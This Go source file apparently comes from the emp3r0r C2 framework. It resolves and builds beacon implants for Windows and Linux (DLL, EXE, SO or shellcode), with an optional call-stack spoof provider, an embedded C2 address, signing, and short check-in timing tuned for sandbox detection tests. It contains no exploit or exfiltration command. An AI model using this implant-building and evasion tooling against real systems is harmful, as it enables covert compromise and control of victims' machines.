package build

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"sync"

	"github.com/jm33-m0/emp3r0r/core/internal/cc/builder"
	"github.com/jm33-m0/emp3r0r/core/internal/live"
)

// AgentSpoofProvider returns the C agent spoof provider for a platform, arch,
// and smw build option. Only Windows amd64/x64 supports smw; "off" selects
// "none", and any other value selects "smw".
func AgentSpoofProvider(platform, arch, smw string) string {
	if !strings.EqualFold(strings.TrimSpace(platform), "windows") {
		return ""
	}
	arch = strings.ToLower(strings.TrimSpace(arch))
	if arch != "" && arch != "amd64" && arch != "x64" {
		return ""
	}
	if strings.EqualFold(strings.TrimSpace(smw), "off") {
		return "none"
	}
	return "smw"
}

// beaconBuildMu serializes BuildBeaconArtifact because builder.MakeConfig
// writes the process-wide live.RuntimeConfig. Operator callers hold
// generationMu, but the MCP server and direct callers do not, so the mutation
// and its timing restore need one lock at this entry point.
var beaconBuildMu sync.Mutex

// A lab capture is much shorter than a fleet deployment. LitterBox stops the
// payload at the end of its dynamic window (~16s), while the C agent draws its
// first check-in delay from one fleet jitter window: interval * jitter%, up to
// 30s with the shipped 60s/50% profile. A detection build therefore embeds a
// lab profile with the minimum one-second poll interval so runtime validation
// commands are picked up before the capture window closes, an initial delay
// that fits the window, and an offline grace that covers post-run verification.
const (
	labPollInterval = 1
	labPollJitter   = 1 // percent of interval
	// labMaxInitialDelay bounds the C agent's first check-in wait. The
	// sandbox kills the process after ~16s; leave startup and transport time.
	labMaxInitialDelay = 2
)

// BeaconPlan is the resolved beacon stage: which implementation builds the
// agent, on which platform, and which artefact shape it produces. Runtime and
// kind are independent; neither is inferred from the other or from the loader.
type BeaconPlan struct {
	Runtime   string
	Platform  string
	Kind      string
	Arch      string
	SourceDir string
}

// AgentType is the builder payload-type name used by manifests.
func (p BeaconPlan) AgentType() string {
	payloadType, err := builder.BeaconPayloadType(p.Platform, p.Kind)
	if err != nil {
		return ""
	}
	return payloadType
}

// BeaconKindFromType accepts both the builder payload type and a bare kind.
func BeaconKindFromType(value string) string {
	switch strings.ToLower(strings.TrimSpace(value)) {
	case "", "auto":
		return ""
	case builder.BeaconKindEXE, builder.BeaconKindDLL, builder.BeaconKindSO, builder.BeaconKindPICO:
		return strings.ToLower(strings.TrimSpace(value))
	}
	return builder.BeaconKindForPayloadType(strings.ToLower(strings.TrimSpace(value)))
}

// ResolveBeacon validates the beacon stage before a loop or a build starts. It
// reads the source tree to pick the runtime when the operator left it on auto,
// then checks that the tree is what the runtime expects. A C tree passed to a
// Go build is rejected here with the tree names, not later inside a compiler.
func ResolveBeacon(platform, runtime, kind, sourceDir, moduleDir string) (BeaconPlan, error) {
	platform = strings.ToLower(strings.TrimSpace(platform))
	if platform != platformWindows && platform != platformLinux {
		return BeaconPlan{}, fmt.Errorf("beacon platform must be windows or linux, got %q", platform)
	}
	runtime = normalizeBeaconRuntime(runtime)
	rawKind := strings.TrimSpace(kind)
	kind = BeaconKindFromType(rawKind)
	if rawKind != "" && !strings.EqualFold(rawKind, "auto") && kind == "" {
		return BeaconPlan{}, fmt.Errorf("unknown beacon type %q (use auto, windows_dll, windows_executable, windows_pico, or linux_so)", rawKind)
	}
	sourceDir = strings.TrimSpace(sourceDir)

	detected := detectBeaconRuntime(sourceDir)
	runtime, err := resolveBeaconRuntime(platform, runtime, kind, detected)
	if err != nil {
		return BeaconPlan{}, err
	}
	if detected != "" && detected != runtime {
		return BeaconPlan{}, fmt.Errorf("beacon source %q is a %s tree, not %s; pass --agent-runtime %s or the matching source directory",
			sourceDir, detected, runtime, detected)
	}
	sourceDir, err = resolveBeaconSourceDir(runtime, sourceDir, moduleDir)
	if err != nil {
		return BeaconPlan{}, err
	}
	kind = defaultBeaconKind(platform, kind)
	if err := validateBeaconKind(platform, kind, runtime); err != nil {
		return BeaconPlan{}, err
	}

	return BeaconPlan{
		Runtime: runtime, Platform: platform, Kind: kind,
		Arch: "amd64", SourceDir: sourceDir,
	}, nil
}

// ResolveLoopBeacon resolves the beacon stage for a detection loop. On Windows
// the C agent builds a self-contained Crystal Palace PICO directly, so an auto
// agent type selects windows_pico unless explicit producers or an
// operator-supplied shellcode pin the pipeline to a DLL or EXE.
func ResolveLoopBeacon(platform, runtime, agentType, sourceDir, moduleDir string, hasProducers, hasOperatorShellcode bool) (BeaconPlan, error) {
	rawType := strings.TrimSpace(agentType)
	plan, err := ResolveBeacon(platform, runtime, rawType, sourceDir, moduleDir)
	if err != nil {
		return plan, err
	}
	if BeaconKindFromType(rawType) != "" || plan.Platform != platformWindows ||
		plan.Runtime != "c" || hasProducers || hasOperatorShellcode {
		return plan, nil
	}
	return ResolveBeacon(plan.Platform, plan.Runtime, builder.BeaconKindPICO, plan.SourceDir, moduleDir)
}

func normalizeBeaconRuntime(runtime string) string {
	runtime = strings.ToLower(strings.TrimSpace(runtime))
	if runtime == "auto" {
		return ""
	}
	return runtime
}

func resolveBeaconRuntime(platform, runtime, kind, detected string) (string, error) {
	if runtime == "" {
		runtime = detected
	}
	if runtime == "" {
		switch {
		case kind == builder.BeaconKindPICO:
			runtime = "c"
		case platform == platformWindows:
			runtime = "go"
		default:
			runtime = "c"
		}
	}
	switch runtime {
	case "go", "c":
		return runtime, nil
	default:
		return "", fmt.Errorf("unknown beacon runtime %q (available: %s)", runtime, strings.Join(builder.BeaconRuntimes, ", "))
	}
}

func resolveBeaconSourceDir(runtime, sourceDir, moduleDir string) (string, error) {
	if sourceDir == "" {
		switch runtime {
		case "go":
			sourceDir = defaultGoBeaconSourceDir(moduleDir)
			// A Go build may also use the installed source or the prebuilt
			// stub; an empty directory is valid and decided by the builder.
		case "c":
			if moduleDir == "" {
				return "", fmt.Errorf("a C beacon needs --agent-source-dir")
			}
			sourceDir = DefaultAgentSourceDir(moduleDir)
			if !isDir(sourceDir) {
				return "", fmt.Errorf("c beacon source %q is not readable", sourceDir)
			}
		}
	}
	sourceDir = ExpandHomePath(sourceDir)
	if sourceDir != "" && !isDir(sourceDir) {
		return "", fmt.Errorf("beacon source directory %q is not readable", sourceDir)
	}
	return sourceDir, nil
}

func defaultGoBeaconSourceDir(moduleDir string) string {
	if moduleDir != "" {
		if dir := DefaultGoAgentSourceDir(moduleDir); isDir(dir) {
			return dir
		}
	}
	if dir, err := builder.GoAgentSourceDir(); err == nil {
		return dir
	}
	return ""
}

func defaultBeaconKind(platform, kind string) string {
	if kind != "" {
		return kind
	}
	if platform == platformWindows {
		return builder.BeaconKindDLL
	}
	return builder.BeaconKindSO
}

func validateBeaconKind(platform, kind, runtime string) error {
	if _, err := builder.BeaconPayloadType(platform, kind); err != nil {
		return err
	}
	if kind == builder.BeaconKindSO && platform == platformWindows {
		return fmt.Errorf("a Windows beacon cannot be an SO; use dll or exe")
	}
	if kind == builder.BeaconKindDLL && platform == platformLinux {
		return fmt.Errorf("a Linux beacon cannot be a DLL; use so or exe")
	}
	if kind == builder.BeaconKindPICO {
		if platform != platformWindows {
			return fmt.Errorf("a %s beacon is Windows-only", builder.BeaconKindPICO)
		}
		if runtime != "c" {
			return fmt.Errorf("a %s beacon requires the C agent runtime", builder.BeaconKindPICO)
		}
	}
	return nil
}

func detectBeaconRuntime(dir string) string {
	dir = strings.TrimSpace(dir)
	if dir == "" {
		return ""
	}
	if isRegularFile(filepath.Join(dir, "go.mod")) && isRegularFile(filepath.Join(dir, "build.py")) {
		return "go"
	}
	if isRegularFile(filepath.Join(dir, "Makefile")) {
		return "c"
	}
	return ""
}

func isRegularFile(path string) bool {
	info, err := os.Stat(path)
	return err == nil && info.Mode().IsRegular()
}

func isDir(path string) bool {
	info, err := os.Stat(path)
	return err == nil && info.IsDir()
}

// BuildBeaconArtifact builds one beacon from the resolved stage. The operator
// console, the MCP server, and the loop's rotation all call this function, so
// runtime selection and the signed fallback live in one place.
func BuildBeaconArtifact(ccAddress string, opts AgentBuildOptions, sign func(uuid string) (string, error)) (*AgentBuildResult, error) {
	plan, err := ResolveBeacon(opts.Platform, opts.Runtime, opts.Kind, opts.SourceDir, "")
	if err != nil {
		return nil, err
	}
	arch := strings.TrimSpace(opts.Arch)
	if arch == "" {
		arch = plan.Arch
	}

	interval, jitter, err := labBeaconTiming(opts)
	if err != nil {
		return nil, err
	}
	agentCfg := builder.AgentConfig{
		BuildTags:    opts.BuildTags,
		PollInterval: &interval,
		Jitter:       &jitter,
	}
	if strings.TrimSpace(ccAddress) != "" {
		cc := strings.TrimSpace(ccAddress)
		agentCfg.CCAddress = &cc
	}
	libc := strings.TrimSpace(opts.Libc)
	if libc == "" {
		libc = "glibc"
	}
	glibc := strings.TrimSpace(opts.Glibc)
	if glibc == "" {
		glibc = "2.17"
	}
	dynload := strings.TrimSpace(opts.Dynload)
	if dynload == "" {
		dynload = "auto"
	}
	// MakeConfig applies the build options to the process-wide runtime config
	// before embedding it. The lab timing is per-build, so put the operator's
	// profile back for every other generator in this process. Hold the lock
	// until the restore below has run; defers are LIFO, so the restore runs
	// before the unlock.
	beaconBuildMu.Lock()
	defer beaconBuildMu.Unlock()
	effectiveCC := strings.TrimSpace(ccAddress)
	prevInterval, prevJitter := 0, 0
	haveLive := live.RuntimeConfig != nil
	if haveLive {
		prevInterval, prevJitter = live.RuntimeConfig.PollInterval, live.RuntimeConfig.Jitter
		if effectiveCC == "" {
			effectiveCC = strings.TrimSpace(live.RuntimeConfig.CCAddress)
		}
	}
	defer func() {
		if haveLive {
			live.RuntimeConfig.PollInterval = prevInterval
			live.RuntimeConfig.Jitter = prevJitter
		}
	}()

	providers := builder.CAgentProviders{
		Arch:     arch,
		Spoof:    opts.Spoof,
		Resolver: EffectiveAgentResolver(effectiveCC, plan.Runtime, opts.Resolver),
	}
	if plan.Platform == platformLinux {
		dynload = builder.CAgentDynloadForLibc(libc, dynload, false)
		providers.Libc = libc
		providers.Glibc = glibc
		providers.Dynload = dynload
	}

	result, err := builder.BuildBeacon(builder.BeaconBuildOptions{
		Runtime: plan.Runtime, Platform: plan.Platform, Kind: plan.Kind,
		Arch: arch, SourceDir: plan.SourceDir,
		Config: agentCfg, Providers: providers, Sign: sign,
	})
	if err != nil {
		return nil, err
	}
	if result == nil || strings.TrimSpace(result.OutputFile) == "" {
		return nil, fmt.Errorf("%s beacon build produced no artifact", plan.Runtime)
	}
	artifact, err := InspectArtifact(result.OutputFile)
	if err != nil {
		return nil, err
	}
	built := &AgentBuildResult{
		ArtifactPath: result.OutputFile, ShellcodePath: result.OutputFile,
		Type: plan.AgentType(), Runtime: plan.Runtime, Kind: plan.Kind,
		Arch: arch, Platform: plan.Platform,
		AgentUUID: result.AgentUUID, SHA256: artifact.SHA256, Size: artifact.Size,
	}
	if plan.Platform == platformWindows && plan.Kind != builder.BeaconKindPICO {
		built.ShellcodePath = ""
	}
	return built, nil
}

// labBeaconTiming resolves the schedule a detection build embeds. The C agent
// waits a random time inside one jitter window before its first check-in, so a
// fleet profile (up to 30s) can outlive the sandbox's capture window and never
// reach the C2. Overrides may shorten the schedule but not exceed the window.
func labBeaconTiming(opts AgentBuildOptions) (int, int, error) {
	interval := opts.PollInterval
	if interval <= 0 {
		interval = labPollInterval
	}
	jitter := opts.Jitter
	if jitter <= 0 {
		jitter = labPollJitter
	}
	if err := builder.ValidateCAgentPollTiming(interval, jitter); err != nil {
		return 0, 0, err
	}
	if initial := interval * jitter / 100; initial > labMaxInitialDelay {
		return 0, 0, fmt.Errorf("lab beacon initial delay %ds exceeds the %ds sandbox limit; lower the interval or jitter",
			initial, labMaxInitialDelay)
	}
	return interval, jitter, nil
}
